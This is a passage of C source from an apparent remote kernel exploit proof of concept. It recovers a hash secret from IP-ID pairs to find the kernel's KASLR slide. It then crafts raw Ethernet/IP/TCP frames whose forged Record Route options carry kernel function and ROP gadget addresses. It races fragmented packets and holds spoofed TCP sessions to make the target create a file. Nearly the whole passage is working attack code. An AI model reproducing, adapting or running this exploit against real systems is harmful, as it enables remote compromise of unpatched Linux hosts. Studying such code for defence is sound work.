	a += seed;
	b += seed;
	c += seed;
	c ^= b;
	c -= rol(b, 14);
	a ^= c;
	a -= rol(c, 11);
	b ^= a;
	b -= rol(a, 25);
	c ^= b;
	c -= rol(b, 16);
	a ^= c;
	a -= rol(c, 4);
	b ^= a;
	b -= rol(a, 14);
	c ^= b;
	c -= rol(b, 24);
	return c;
}

static inline bool ipid_pair_matches(const struct solver_input *input,
				     uint32_t target_word, unsigned int index,
				     uint32_t pmix, uint32_t secret)
{
	return ((jhash3(input->pairs[index].address_a, target_word, pmix,
			secret) ^
		 jhash3(input->pairs[index].address_b, target_word, pmix,
			secret)) &
		2047U) == 0;
}

struct slide_result {
	uint64_t candidates;
	uint32_t sole_secret;
	unsigned int sole_support;
	double elapsed_seconds;
};

static struct slide_result search_slide(const struct solver_input *input,
					uint32_t target_word,
					unsigned int slide)
{
	struct slide_result result = { 0 };
	uint32_t mix = (uint32_t)((UINT64_C(0xffffffff81cd6600) +
				   ((uint64_t)slide << 21)) >>
				  6);
	uint32_t pmix = 1U ^ mix;
	unsigned int train_need = input->count - 2;

	for (uint64_t key = 0; key < (UINT64_C(1) << 32); key++) {
		uint32_t secret = (uint32_t)key;
		unsigned int support = 0;

		if (!ipid_pair_matches(input, target_word, input->count - 1,
				       pmix, secret))
			continue;
		for (unsigned int i = 0; i < input->count - 1; i++) {
			support += ipid_pair_matches(input, target_word, i,
						     pmix, secret);
			if (support + input->count - i - 2 < train_need)
				break;
		}
		if (support < train_need)
			continue;
		result.candidates++;
		if (result.candidates == 1) {
			result.sole_secret = secret;
			result.sole_support = support + 1;
		}
	}
	return result;
}

static double monotonic_seconds(void)
{
	struct timespec t;

	if (clock_gettime(CLOCK_MONOTONIC, &t))
		ui_fail_errno(2, "slide calculation clock");
	return t.tv_sec + t.tv_nsec / 1e9;
}

struct solver_job {
	pthread_t thread;
	const struct solver_input *input;
	uint32_t target_word;
	unsigned int first_slide;
	struct slide_result results[SLIDES_PER_WORKER];
};

static atomic_uint slides_checked;

static void *solver_worker_main(void *argument)
{
	struct solver_job *job = argument;

	for (unsigned int offset = 0; offset < SLIDES_PER_WORKER; offset++) {
		unsigned int slide = job->first_slide + offset;
		double start = monotonic_seconds();

		job->results[offset] =
			search_slide(job->input, job->target_word, slide);
		job->results[offset].elapsed_seconds =
			monotonic_seconds() - start;
		unsigned int completed =
			atomic_fetch_add_explicit(&slides_checked, 1,
						  memory_order_relaxed) +
			1;
		ui_progress("Calculating slide", completed, 512,
			    "slides checked");
		trace_printf("[solver] slide=%u/%u candidates=%" PRIu64
			     " elapsed_s=%.3f\n",
			     slide + 1, 512U, job->results[offset].candidates,
			     job->results[offset].elapsed_seconds);
		fflush(stdout);
	}
	return NULL;
}

static void solve_slide_parallel(const struct poc_config *config,
				 const struct solver_input *input,
				 uint32_t *slide_bytes)
{
	struct solver_job jobs[SOLVER_WORKERS] = { 0 };
	uint64_t total_candidates = 0;
	unsigned int unique_slide = 512;

	if (input->count < MIN_PAIRS || input->count > MAX_PAIRS)
		ui_fail(3, "usable IP-ID pairs outside accepted range: %u",
			input->count);
	atomic_store_explicit(&slides_checked, 0, memory_order_relaxed);
	trace_printf("[solver] started workers=%u slides=%u pairs=%u\n",
		     SOLVER_WORKERS, 512U, input->count);
	fflush(stdout);
	for (unsigned int i = 0; i < SOLVER_WORKERS; i++) {
		int rc;

		jobs[i].input = input;
		jobs[i].target_word = config->target.s_addr;
		jobs[i].first_slide = i * SLIDES_PER_WORKER;
		rc = pthread_create(&jobs[i].thread, NULL, solver_worker_main,
				    &jobs[i]);
		if (rc != 0) {
			ui_fail(3, "could not start slide worker: %s",
				strerror(rc));
		}
	}
	for (unsigned int i = 0; i < SOLVER_WORKERS; i++) {
		int rc = pthread_join(jobs[i].thread, NULL);

		if (rc != 0) {
			ui_fail(3, "could not join slide worker: %s",
				strerror(rc));
		}
	}
	for (unsigned int i = 0; i < SOLVER_WORKERS; i++) {
		for (unsigned int offset = 0; offset < SLIDES_PER_WORKER;
		     offset++) {
			const struct slide_result *result =
				&jobs[i].results[offset];
			unsigned int slide = jobs[i].first_slide + offset;

			total_candidates += result->candidates;
			if (result->candidates != 0) {
				unique_slide = slide;
				trace_printf(
					"[solver] candidate slide=0x%08x count=%" PRIu64
					" secret=0x%08" PRIx32 " support=%u\n",
					slide << 21, result->candidates,
					result->sole_secret,
					result->sole_support);
			}
		}
	}
	trace_printf("[solver] complete slides=%u candidates=%" PRIu64 "\n",
		     512U, total_candidates);
	if (total_candidates != 1 || unique_slide >= 512)
		ui_fail(3, "unique slide not found (candidates: %" PRIu64 ")",
			total_candidates);
	*slide_bytes = unique_slide << 21;
	trace_printf("[solver] selected slide=0x%08x\n", *slide_bytes);
}

#define TCP_SYN 0x02
#define TCP_RST 0x04
#define TCP_PSH 0x08
#define TCP_ACK 0x10

#define IP_MF_FLAG 0x2000
#define MAX_FRAME 160

struct eth_wire {
	uint8_t dst[6];
	uint8_t src[6];
	uint16_t proto;
} __attribute__((packed));

struct ip_wire {
#if __BYTE_ORDER__ == __ORDER_LITTLE_ENDIAN__
	uint8_t ihl : 4;
	uint8_t version : 4;
#else
	uint8_t version : 4;
	uint8_t ihl : 4;
#endif
	uint8_t tos;
	uint16_t total_len;
	uint16_t id;
	uint16_t frag_off;
	uint8_t ttl;
	uint8_t protocol;
	uint16_t check;
	uint32_t saddr;
	uint32_t daddr;
} __attribute__((packed));

struct tcp_wire {
	uint16_t source;
	uint16_t dest;
	uint32_t seq;
	uint32_t ack_seq;
	uint8_t doff_res;
	uint8_t flags;
	uint16_t window;
	uint16_t check;
	uint16_t urg_ptr;
} __attribute__((packed));

struct frame {
	uint8_t data[MAX_FRAME];
	size_t len;
};

struct race_worker {
	pthread_t thread;
	int fd;
	int cpu;
	uint64_t delay_ns;
	struct frame frame;
	atomic_uint_fast64_t done;
};

struct writer_context {
	struct sockaddr_ll tx_address;
	atomic_uint_fast64_t race_epoch;
	atomic_uint_fast64_t race_start_ns;
	atomic_int workers_ready;
	atomic_bool workers_stop;
	uint8_t creator_path[sizeof(CREATED_FILE_PATH_PADDED) - 8];
	uint64_t creat_runtime;
	uint8_t creat_word[8];
	uint64_t gadget_runtime;
	uint8_t gadget_word[8];
	uint64_t late_safe_ret_runtime;
	uint8_t late_safe_ret_word[8];
};

static struct writer_context writer;

static const uint64_t linked_sys_creat = UINT64_C(0xffffffff8120e9a0);
static const uint64_t linked_creator_gadget = UINT64_C(0xffffffff814acaf5);

static const uint64_t linked_safe_return = UINT64_C(0xffffffff815d0407);
static void die(const char *what);

static void set_creator_for_slide(uint32_t slide)
{
	if (slide >= 0x40000000U || (slide & 0x001fffffU))
		die("invalid source-derived KASLR slide");
	memcpy(writer.creator_path, CREATED_FILE_PATH_SUFFIX,
	       sizeof(writer.creator_path));
	writer.creat_runtime = linked_sys_creat + slide;
	writer.gadget_runtime = linked_creator_gadget + slide;
	writer.late_safe_ret_runtime = linked_safe_return + slide;
	for (unsigned int i = 0; i < 8; i++) {
		writer.creat_word[i] =
			(uint8_t)(writer.creat_runtime >> (8 * i));
		writer.gadget_word[i] =
			(uint8_t)(writer.gadget_runtime >> (8 * i));
		writer.late_safe_ret_word[i] =
			(uint8_t)(writer.late_safe_ret_runtime >> (8 * i));
	}
	if (writer.late_safe_ret_word[0] != 7 ||
	    writer.late_safe_ret_word[1] != 4 ||
	    writer.late_safe_ret_word[2] <= 4 ||
	    writer.late_safe_ret_word[4] != 0xff ||
	    writer.late_safe_ret_word[5] != 0xff ||
	    writer.late_safe_ret_word[6] != 0xff ||
	    writer.late_safe_ret_word[7] != 0xff)
		die("slide does not encode a valid Record Route safe return");
	trace_printf(
		"[writer] creator addresses creat=0x%016llx gadget=0x%016llx slide=0x%08x runtime_creat=0x%016llx runtime_gadget=0x%016llx\n",
		(unsigned long long)linked_sys_creat,
		(unsigned long long)linked_creator_gadget, slide,
		(unsigned long long)writer.creat_runtime,
		(unsigned long long)writer.gadget_runtime);
	trace_printf(
		"[writer] safe return linked=0x%016llx runtime=0x%016llx record_route_option=%02x:%02x:%02x:%02x\n",
		(unsigned long long)linked_safe_return,
		(unsigned long long)writer.late_safe_ret_runtime,
		writer.late_safe_ret_word[0], writer.late_safe_ret_word[1],
		writer.late_safe_ret_word[2], writer.late_safe_ret_word[3]);
	trace_printf("[writer] creator path name=%s padded=%s suffix=%s\n",
		     CREATED_FILE_NAME, CREATED_FILE_PATH_PADDED,
		     CREATED_FILE_PATH_SUFFIX);
}

static void die(const char *what)
{
	ui_fail(EXIT_FAILURE, "%s", what);
}

static void short_sleep_ns(long ns)
{
	struct timespec ts = {
		.tv_sec = ns / 1000000000L,
		.tv_nsec = ns % 1000000000L,
	};

	while (nanosleep(&ts, &ts) != 0 && errno == EINTR)
		;
}

static uint16_t checksum_host(const void *data, size_t len)
{
	const uint8_t *p = data;
	uint32_t sum = 0;

	while (len >= 2) {
		sum += ((uint16_t)p[0] << 8) | p[1];
		p += 2;
		len -= 2;
	}
	if (len)
		sum += (uint16_t)p[0] << 8;
	while (sum >> 16)
		sum = (sum & 0xffffU) + (sum >> 16);
	return (uint16_t)~sum;
}

static uint16_t tcp_checksum(uint32_t saddr, uint32_t daddr, const uint8_t *tcp,
			     size_t tcp_len)
{
	uint8_t pseudo[12 + 64];
	uint16_t nlen;

	if (tcp_len > sizeof(pseudo) - 12)
		ui_fail(EXIT_FAILURE, "internal TCP header length exceeded");
	memcpy(pseudo, &saddr, 4);
	memcpy(pseudo + 4, &daddr, 4);
	pseudo[8] = 0;
	pseudo[9] = IPPROTO_TCP;
	nlen = htons((uint16_t)tcp_len);
	memcpy(pseudo + 10, &nlen, 2);
	memcpy(pseudo + 12, tcp, tcp_len);
	return checksum_host(pseudo, 12 + tcp_len);
}

static int packet_socket(const char *ifname, bool nonblock)
{
	struct sockaddr_ll bind_addr = { 0 };
	struct timeval send_timeout = { .tv_sec = 2, .tv_usec = 0 };
	int fd, ifindex, flags;

	ifindex = if_nametoindex(ifname);
	if (!ifindex) {
		errno = ENODEV;
		ui_fail_errno(EXIT_FAILURE, "writer interface lookup");
	}
	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
	if (fd < 0)
		ui_fail_errno(EXIT_FAILURE, "writer packet socket");
	bind_addr.sll_family = AF_PACKET;
	bind_addr.sll_protocol = htons(ETH_P_ALL);
	bind_addr.sll_ifindex = ifindex;
	if (bind(fd, (struct sockaddr *)&bind_addr, sizeof(bind_addr)) != 0)
		ui_fail_errno(EXIT_FAILURE, "writer packet socket bind");
	if (setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &send_timeout,
		       sizeof(send_timeout)) != 0)
		ui_fail_errno(EXIT_FAILURE, "writer send timeout setup");
	if (nonblock) {
		flags = fcntl(fd, F_GETFL, 0);
		if (flags < 0 || fcntl(fd, F_SETFL, flags | O_NONBLOCK) != 0)
			ui_fail_errno(EXIT_FAILURE,
				      "writer nonblocking socket setup");
	}
	return fd;
}

static void send_frame(int fd, const struct frame *frame)
{
	ssize_t n;

	do {
		n = sendto(fd, frame->data, frame->len, 0,
			   (struct sockaddr *)&writer.tx_address,
			   sizeof(writer.tx_address));
	} while (n < 0 && errno == EINTR);
	if (n != (ssize_t)frame->len)
		ui_fail_errno(EXIT_FAILURE, "packet send");
}

static void fill_eth(struct eth_wire *eth, const uint8_t src_mac[6],
		     const uint8_t dst_mac[6])
{
	memcpy(eth->dst, dst_mac, 6);
	memcpy(eth->src, src_mac, 6);
	eth->proto = htons(ETH_P_IP);
}

static void finish_ip_checksum(struct ip_wire *ip)
{
	ip->check = 0;
	ip->check = htons(checksum_host(ip, (size_t)ip->ihl * 4));
}

static void build_tcp_frame(struct frame *out, const uint8_t src_mac[6],
			    const uint8_t dst_mac[6], uint32_t src_ip,
			    uint32_t dst_ip, uint16_t sport, uint16_t dport,
			    uint32_t seq, uint32_t ack_seq, uint8_t flags,
			    uint16_t ip_id, bool ip_options,
			    const uint8_t *tcp_options, size_t tcp_opt_len)
{
	struct eth_wire *eth = (struct eth_wire *)out->data;
	struct ip_wire *ip = (struct ip_wire *)(out->data + sizeof(*eth));
	const size_t ip_opt_len = ip_options ? 4 : 0;
	const size_t ip_len = sizeof(*ip) + ip_opt_len;
	const size_t tcp_len = sizeof(struct tcp_wire) + tcp_opt_len;
	struct tcp_wire *tcp;
	uint8_t *ipopt;

	if ((tcp_opt_len & 3) || tcp_opt_len > 40)
		die("bad TCP option length");
	memset(out, 0, sizeof(*out));
	fill_eth(eth, src_mac, dst_mac);
	ip->version = 4;
	ip->ihl = (uint8_t)(ip_len / 4);
	ip->total_len = htons((uint16_t)(ip_len + tcp_len));
	ip->id = htons(ip_id);
	ip->frag_off = 0;
	ip->ttl = 64;
	ip->protocol = IPPROTO_TCP;
	ip->saddr = src_ip;
	ip->daddr = dst_ip;
	if (ip_options) {
		ipopt = (uint8_t *)(ip + 1);
		memcpy(ipopt, writer.late_safe_ret_word, 4);
	}
	tcp = (struct tcp_wire *)(out->data + sizeof(*eth) + ip_len);
	tcp->source = htons(sport);
	tcp->dest = htons(dport);
	tcp->seq = htonl(seq);
	tcp->ack_seq = htonl(ack_seq);
	tcp->doff_res = (uint8_t)((tcp_len / 4) << 4);
	tcp->flags = flags;
	tcp->window = htons(64240);
	if (tcp_opt_len)
		memcpy((uint8_t *)(tcp + 1), tcp_options, tcp_opt_len);
	tcp->check = 0;
	tcp->check = htons(
		tcp_checksum(src_ip, dst_ip, (const uint8_t *)tcp, tcp_len));
	finish_ip_checksum(ip);
	out->len = sizeof(*eth) + ip_len + tcp_len;
	if (out->len < ETH_ZLEN)
		out->len = ETH_ZLEN;
}

static const uint8_t held_http_prefix[] = "GET / HTTP/1.1\r\nHost: h\r\n";

static void build_held_data_frame(struct frame *out, const uint8_t src_mac[6],
				  const uint8_t dst_mac[6], uint32_t src_ip,
				  uint32_t dst_ip, uint16_t sport,
				  uint16_t dport, uint32_t seq,
				  uint32_t ack_seq, uint16_t ip_id)
{
	struct eth_wire *eth;
	struct ip_wire *ip;
	struct tcp_wire *tcp;
	const size_t payload_len = sizeof(held_http_prefix) - 1;
	const size_t tcp_len = sizeof(*tcp) + payload_len;

	if (tcp_len > 64 || sizeof(*eth) + sizeof(*ip) + tcp_len > MAX_FRAME)
		die("held data frame length");
	build_tcp_frame(out, src_mac, dst_mac, src_ip, dst_ip, sport, dport,
			seq, ack_seq, TCP_ACK | TCP_PSH, ip_id, false, NULL, 0);
	eth = (struct eth_wire *)out->data;
	ip = (struct ip_wire *)(out->data + sizeof(*eth));
	tcp = (struct tcp_wire *)(ip + 1);
	memcpy((uint8_t *)(tcp + 1), held_http_prefix, payload_len);
	ip->total_len = htons((uint16_t)(sizeof(*ip) + tcp_len));
	tcp->check = 0;
	tcp->check = htons(
		tcp_checksum(src_ip, dst_ip, (const uint8_t *)tcp, tcp_len));
	finish_ip_checksum(ip);
	out->len = sizeof(*eth) + sizeof(*ip) + tcp_len;
	if (out->len < ETH_ZLEN)
		out->len = ETH_ZLEN;
}

static void build_record_route_ack_frame(struct frame *out, const uint8_t src_mac[6],
				 const uint8_t dst_mac[6], uint32_t src_ip,
				 uint32_t dst_ip, uint16_t sport,
				 uint16_t dport, uint16_t ip_id,
				 uint8_t forged_optlen)
{
	struct eth_wire *eth;
	struct ip_wire *ip;
	struct tcp_wire *tcp;
	uint8_t *rr;

	build_tcp_frame(out, src_mac, dst_mac, src_ip, dst_ip, sport, dport,
			0x97510000U + ip_id, 0x58210000U + ip_id, TCP_ACK,
			ip_id, false, NULL, 0);
	eth = (struct eth_wire *)out->data;
	ip = (struct ip_wire *)(out->data + sizeof(*eth));
	tcp = (struct tcp_wire *)((uint8_t *)(ip + 1) + 40);
	memmove(tcp, ip + 1, sizeof(*tcp));
	rr = (uint8_t *)(ip + 1);
	memset(rr, 0x41, 40);
	rr[0] = 7;
	rr[1] = 40;
	rr[2] = 41;
	rr[8] = forged_optlen;
	rr[9] = 0;
	rr[10] = 0;
	rr[11] = 0;
	rr[12] = 0;

	memcpy(rr + 16, writer.late_safe_ret_word, 8);
	memset(rr + 24, 0, 8);
	memcpy(rr + 32, writer.gadget_word, 8);
	ip->ihl = 15;
	ip->total_len = htons(80);
	tcp->check = 0;
	tcp->check = htons(tcp_checksum(src_ip, dst_ip, (const uint8_t *)tcp,
					sizeof(*tcp)));
	finish_ip_checksum(ip);
	out->len = sizeof(*eth) + 80;
}

static void set_record_route_creat_payload(struct frame *out)
{
	static const uint8_t empty_word[8];
	struct ip_wire *ip =
		(struct ip_wire *)(out->data + sizeof(struct eth_wire));
	uint8_t *rr = (uint8_t *)(ip + 1);

	if (ip->ihl != 15 || ntohs(ip->total_len) != 80 || rr[0] != 7 ||
	    rr[1] != 40 || rr[2] != 41 || rr[8] != 128 ||
	    memcmp(rr + 16, writer.late_safe_ret_word, 8) != 0 ||
	    memcmp(rr + 24, empty_word, sizeof(empty_word)) != 0 ||
	    memcmp(rr + 32, writer.gadget_word, 8) != 0)
		die("invalid Record Route payload layout");
	memcpy(rr + 8, writer.creator_path, sizeof(writer.creator_path));
	memcpy(rr + 16, writer.creat_word, 8);
	memset(rr + 24, 0, 8);
	memcpy(rr + 32, writer.gadget_word, 8);
	finish_ip_checksum(ip);
}

static void run_creator_maintenance(int txfd, const uint8_t source_mac[6],
				    const uint8_t next_hop_mac[6], uint32_t sip,
				    uint32_t target_ip, uint16_t dport)
{
	struct frame creator;
	uint64_t begin = monotonic_ns();
	uint64_t bursts = 0;

	trace_printf("[writer] maintenance started duration_ns=%" PRIu64
		     " interval_ns=%" PRIu64 " packets_per_burst=%u\n",
		     CREATOR_MAINTENANCE_NS, CREATOR_MAINTENANCE_INTERVAL_NS,
		     CREATOR_MAINTENANCE_PACKETS);
	fflush(stdout);
	for (;;) {
		uint64_t requested = bursts * CREATOR_MAINTENANCE_INTERVAL_NS;
		uint64_t elapsed;

		if (requested >= CREATOR_MAINTENANCE_NS)
			break;
		elapsed = monotonic_ns() - begin;
		if (elapsed < requested)
			short_sleep_ns((long)(requested - elapsed));
		for (unsigned int j = 0; j < CREATOR_MAINTENANCE_PACKETS; j++) {
			uint16_t packet_id =
				(uint16_t)(UINT64_C(0x9000) +
					   bursts *
						   CREATOR_MAINTENANCE_PACKETS +
					   j);

			build_record_route_ack_frame(&creator, source_mac, next_hop_mac,
					     sip, target_ip,
					     (uint16_t)(62000U + j), dport,
					     packet_id, 128);
			set_record_route_creat_payload(&creator);
			send_frame(txfd, &creator);
		}
		bursts++;
		if ((bursts % 50U) == 0) {
			uint64_t elapsed_seconds =
				(monotonic_ns() - begin) / UINT64_C(1000000000);
			ui_progress("Maintaining payload", elapsed_seconds,
				    CREATOR_MAINTENANCE_NS /
					    UINT64_C(1000000000),
				    "seconds");
			trace_printf(
				"[writer] maintenance elapsed_ms=%" PRIu64
				" bursts=%" PRIu64 " packets=%" PRIu64 "\n",
				(monotonic_ns() - begin) / UINT64_C(1000000),
				bursts, bursts * CREATOR_MAINTENANCE_PACKETS);
			fflush(stdout);
		}
	}
	trace_printf("[writer] maintenance complete elapsed_ms=%" PRIu64
		     " bursts=%" PRIu64 " packets=%" PRIu64 "\n",
		     (monotonic_ns() - begin) / UINT64_C(1000000), bursts,
		     bursts * CREATOR_MAINTENANCE_PACKETS);
	fflush(stdout);
}

static void build_ack_fragments(const struct frame *full_ack, uint16_t frag_id,
				struct frame *first, struct frame *last)
{
	const struct eth_wire *full_eth =
		(const struct eth_wire *)full_ack->data;
	const struct ip_wire *full_ip =
		(const struct ip_wire *)(full_ack->data + sizeof(*full_eth));
	const size_t full_ihl = (size_t)full_ip->ihl * 4;
	const uint8_t *tcp = full_ack->data + sizeof(*full_eth) + full_ihl;
	struct eth_wire *eth;
	struct ip_wire *ip;
	uint8_t *payload;

	if (ntohs(full_ip->total_len) - full_ihl != sizeof(struct tcp_wire)) {
		ui_fail(EXIT_FAILURE,
			"internal fragmented ACK layout mismatch");
	}

	memset(first, 0, sizeof(*first));
	eth = (struct eth_wire *)first->data;
	memcpy(eth, full_eth, sizeof(*eth));
	ip = (struct ip_wire *)(first->data + sizeof(*eth));
	memcpy(ip, full_ip, sizeof(*ip));
	ip->ihl = 6;
	ip->total_len = htons(24 + 8);
	ip->id = htons(frag_id);
	ip->frag_off = htons(IP_MF_FLAG);
	memcpy((uint8_t *)(ip + 1), (const uint8_t *)(full_ip + 1), 4);
	payload = first->data + sizeof(*eth) + 24;
	memcpy(payload, tcp, 8);
	finish_ip_checksum(ip);
	first->len = sizeof(*eth) + 24 + 8;
	if (first->len < ETH_ZLEN)
		first->len = ETH_ZLEN;

	memset(last, 0, sizeof(*last));
	eth = (struct eth_wire *)last->data;
	memcpy(eth, full_eth, sizeof(*eth));
	ip = (struct ip_wire *)(last->data + sizeof(*eth));
	memcpy(ip, full_ip, sizeof(*ip));
	ip->ihl = 5;
	ip->total_len = htons(20 + 12);
	ip->id = htons(frag_id);
	ip->frag_off = htons(1);
	payload = last->data + sizeof(*eth) + 20;
	memcpy(payload, tcp + 8, 12);
	finish_ip_checksum(ip);
	last->len = sizeof(*eth) + 20 + 12;
	if (last->len < ETH_ZLEN)
		last->len = ETH_ZLEN;
}

static bool synack_matches(const uint8_t *buf, size_t len, uint32_t target_ip,
			   uint32_t spoof_ip, uint16_t sport, uint16_t dport,
			   uint32_t syn_seq, uint32_t *cookie)
{
	const struct eth_wire *eth;
	const struct ip_wire *ip;
	const struct tcp_wire *tcp;
	size_t ihl;

	if (len < sizeof(*eth) + sizeof(*ip) + sizeof(*tcp))
		return false;
	eth = (const struct eth_wire *)buf;
	if (ntohs(eth->proto) != ETH_P_IP)
		return false;
	ip = (const struct ip_wire *)(buf + sizeof(*eth));
	ihl = (size_t)ip->ihl * 4;
	if (ip->version != 4 || ihl < 20 || ihl > 60 ||
	    ntohs(ip->total_len) < ihl + sizeof(*tcp) ||
	    ntohs(ip->total_len) > len - sizeof(*eth) ||
	    (ntohs(ip->frag_off) & (IP_MF_FLAG | 0x1fffU)) != 0 ||
	    checksum_host(ip, ihl) != 0 ||
	    len < sizeof(*eth) + ihl + sizeof(*tcp) ||
	    ip->protocol != IPPROTO_TCP || ip->saddr != target_ip ||
	    ip->daddr != spoof_ip)
		return false;
	tcp = (const struct tcp_wire *)(buf + sizeof(*eth) + ihl);
	if ((size_t)(tcp->doff_res >> 4) * 4 < sizeof(*tcp) ||
	    (size_t)(tcp->doff_res >> 4) * 4 > ntohs(ip->total_len) - ihl ||
	    ntohs(tcp->source) != dport || ntohs(tcp->dest) != sport ||
	    (tcp->flags & (TCP_SYN | TCP_ACK)) != (TCP_SYN | TCP_ACK) ||
	    ntohl(tcp->ack_seq) != syn_seq + 1)
		return false;
	*cookie = ntohl(tcp->seq);
	return true;
}

static bool wait_synack(int rxfd, uint32_t target_ip, uint32_t spoof_ip,
			uint16_t sport, uint16_t dport, uint32_t syn_seq,
			uint32_t *cookie)
{
	uint8_t buf[2048];
	uint64_t deadline = monotonic_ns() + 100000000ULL;

	for (;;) {
		struct pollfd pfd = { .fd = rxfd, .events = POLLIN };
		uint64_t now = monotonic_ns();
		int timeout_ms;
		int pr;

		if (now >= deadline)
			break;
		timeout_ms = (int)((deadline - now) / 1000000ULL);
		if (timeout_ms < 1)
			timeout_ms = 1;
		pr = poll(&pfd, 1, timeout_ms);
		if (pr < 0) {
			if (errno == EINTR)
				continue;
			ui_fail_errno(EXIT_FAILURE, "SYN-ACK response wait");
		}
		if (pr == 0)
			continue;
		for (;;) {
			ssize_t n = recv(rxfd, buf, sizeof(buf), 0);

			if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
				break;
			if (n < 0 && errno == EINTR)
				continue;
			if (n < 0)
				ui_fail_errno(EXIT_FAILURE, "packet receive");
			if (synack_matches(buf, (size_t)n, target_ip, spoof_ip,
					   sport, dport, syn_seq, cookie))
				return true;
		}
	}
	return false;
}

static void drain_rx(int rxfd)
{
	uint8_t buf[2048];

	while (recv(rxfd, buf, sizeof(buf), 0) >= 0)
		;
	if (errno != EAGAIN && errno != EWOULDBLOCK)
		ui_fail_errno(EXIT_FAILURE, "packet receive drain");
}

enum { SUCCESSOR_BATCH_COUNT = 16 };

struct successor_state {
	uint16_t sport;
	uint16_t id_base;
	uint32_t seq;
	uint32_t server_isn;
	uint32_t data_next;
};

static const uint32_t successor_seq_stride[SUCCESSOR_BATCH_COUNT] = {
	37U, 41U, 43U, 47U, 53U, 59U, 61U,  67U,
	71U, 73U, 79U, 83U, 89U, 97U, 101U, 103U,
};

static uint16_t successor_id_base(unsigned int flow, unsigned int index)
{
	if (index == 0)
		return (uint16_t)(0x6600U + flow);
	if (index == 1)
		return (uint16_t)(0x6b00U + flow);
	if (index == 2)
		return (uint16_t)(0x6d00U + flow);
	return (uint16_t)(0x7000U + index * 0x100U + flow);
}

static void
establish_successor_batch(int txfd, int rxfd, const uint8_t source_mac[6],
			  const uint8_t next_hop_mac[6], uint32_t sip,
			  uint32_t target_ip, uint16_t dport, unsigned int flow,
			  struct successor_state state[SUCCESSOR_BATCH_COUNT])
{
	unsigned int local_flow = flow % WRITER_FLOWS_PER_ALIAS;
	struct frame syn, ack, data;

	for (unsigned int index = 0; index < SUCCESSOR_BATCH_COUNT; index++) {
		bool got_synack = false;
		uint32_t seq_prefix = 0x73500000U + index * 0x00100000U;

		state[index].sport =
			(uint16_t)(21000U + index * 2000U + local_flow);
		state[index].id_base = successor_id_base(flow, index);
		state[index].seq =
			seq_prefix + flow * successor_seq_stride[index];
		state[index].server_isn = 0;
		state[index].data_next =
			state[index].seq + 1U +
			(uint32_t)(sizeof(held_http_prefix) - 1);

		build_tcp_frame(&syn, source_mac, next_hop_mac, sip, target_ip,
				state[index].sport, dport, state[index].seq, 0,
				TCP_SYN, state[index].id_base, false, NULL, 0);
		for (unsigned int retry = 0; retry < 3 && !got_synack;
		     retry++) {
			drain_rx(rxfd);
			send_frame(txfd, &syn);
			got_synack = wait_synack(rxfd, target_ip, sip,
						 state[index].sport, dport,
						 state[index].seq,
						 &state[index].server_isn);
		}
		if (!got_synack) {
			ui_fail(EXIT_FAILURE,
				"successor %u SYN-ACK timeout at attempt %u",
				index + 2U, flow);
		}
		build_tcp_frame(&ack, source_mac, next_hop_mac, sip, target_ip,
				state[index].sport, dport,
				state[index].seq + 1U,
				state[index].server_isn + 1U, TCP_ACK,
				(uint16_t)(state[index].id_base + 1U), false,
				NULL, 0);
		send_frame(txfd, &ack);
		if (index == 0) {
			trace_printf(
				"[writer] successor batch started attempt=%u first_port=%u count=%u\n",
				flow, state[index].sport,
				SUCCESSOR_BATCH_COUNT);
			fflush(stdout);
		}
		build_held_data_frame(&data, source_mac, next_hop_mac, sip,
				      target_ip, state[index].sport, dport,
				      state[index].seq + 1U,
				      state[index].server_isn + 1U,
				      (uint16_t)(state[index].id_base + 2U));
		send_frame(txfd, &data);
		short_sleep_ns(500000L);
	}
	trace_printf(
		"[writer] successors established attempt=%u count=%u first_port=%u last_port=%u held_bytes=%zu\n",
		flow, SUCCESSOR_BATCH_COUNT, state[0].sport,
		state[SUCCESSOR_BATCH_COUNT - 1].sport,
		sizeof(held_http_prefix) - 1);
	fflush(stdout);
}

static void
close_successor_batch(int txfd, const uint8_t source_mac[6],
		      const uint8_t next_hop_mac[6], uint32_t sip,
		      uint32_t target_ip, uint16_t dport, unsigned int flow,
		      const struct successor_state state[SUCCESSOR_BATCH_COUNT])
{
	struct frame rst;

	for (unsigned int index = 0; index < SUCCESSOR_BATCH_COUNT; index++) {
		build_tcp_frame(&rst, source_mac, next_hop_mac, sip, target_ip,
				state[index].sport, dport,
				state[index].data_next,
				state[index].server_isn + 1U, TCP_RST | TCP_ACK,
				(uint16_t)(state[index].id_base + 3U), false,
				NULL, 0);
		send_frame(txfd, &rst);
	}
	short_sleep_ns(10000L);
	for (unsigned int index = 0; index < SUCCESSOR_BATCH_COUNT; index++) {
		build_tcp_frame(&rst, source_mac, next_hop_mac, sip, target_ip,
				state[index].sport, dport,
				state[index].seq + 1U,
				state[index].server_isn + 1U, TCP_RST | TCP_ACK,
				(uint16_t)(state[index].id_base + 4U), false,
				NULL, 0);
		send_frame(txfd, &rst);
	}
	trace_printf("[writer] successors closed attempt=%u count=%u\n", flow,
		     SUCCESSOR_BATCH_COUNT);
	fflush(stdout);
}

static void *race_worker_main(void *arg)
{
	struct race_worker *worker = arg;
	uint64_t seen = 0;
	cpu_set_t set;
	int rc;

	CPU_ZERO(&set);
	CPU_SET(worker->cpu, &set);
	rc = pthread_setaffinity_np(pthread_self(), sizeof(set), &set);
	if (rc != 0) {
		ui_fail(EXIT_FAILURE, "worker CPU %d affinity: %s", worker->cpu,
			strerror(rc));
	}
	atomic_fetch_add_explicit(&writer.workers_ready, 1,
				  memory_order_release);
	while (!atomic_load_explicit(&writer.workers_stop,
				     memory_order_acquire)) {
		uint64_t epoch = atomic_load_explicit(&writer.race_epoch,
						      memory_order_acquire);
		uint64_t start;

		if (epoch == seen) {
			sched_yield();
			continue;
		}
		start = atomic_load_explicit(&writer.race_start_ns,
					     memory_order_acquire);
		while (monotonic_ns() < start + worker->delay_ns)
			;
		send_frame(worker->fd, &worker->frame);
		seen = epoch;
		atomic_store_explicit(&worker->done, epoch,
				      memory_order_release);
	}
	return NULL;
}

static uint32_t attempt_ip(const struct poc_config *config, unsigned int n)
{
	unsigned int group = n / WRITER_FLOWS_PER_ALIAS;
	uint32_t network = ntohl(config->owned_network.s_addr);

	if (group >= OWNED_ALIAS_COUNT)
		die("source address schedule exhausted");

	return htonl(network | (3U + group));
}

enum { ANCHOR_COUNT = 16 };

struct anchor_state {
	uint16_t sport;
	uint32_t seq;
	uint32_t server_isn;
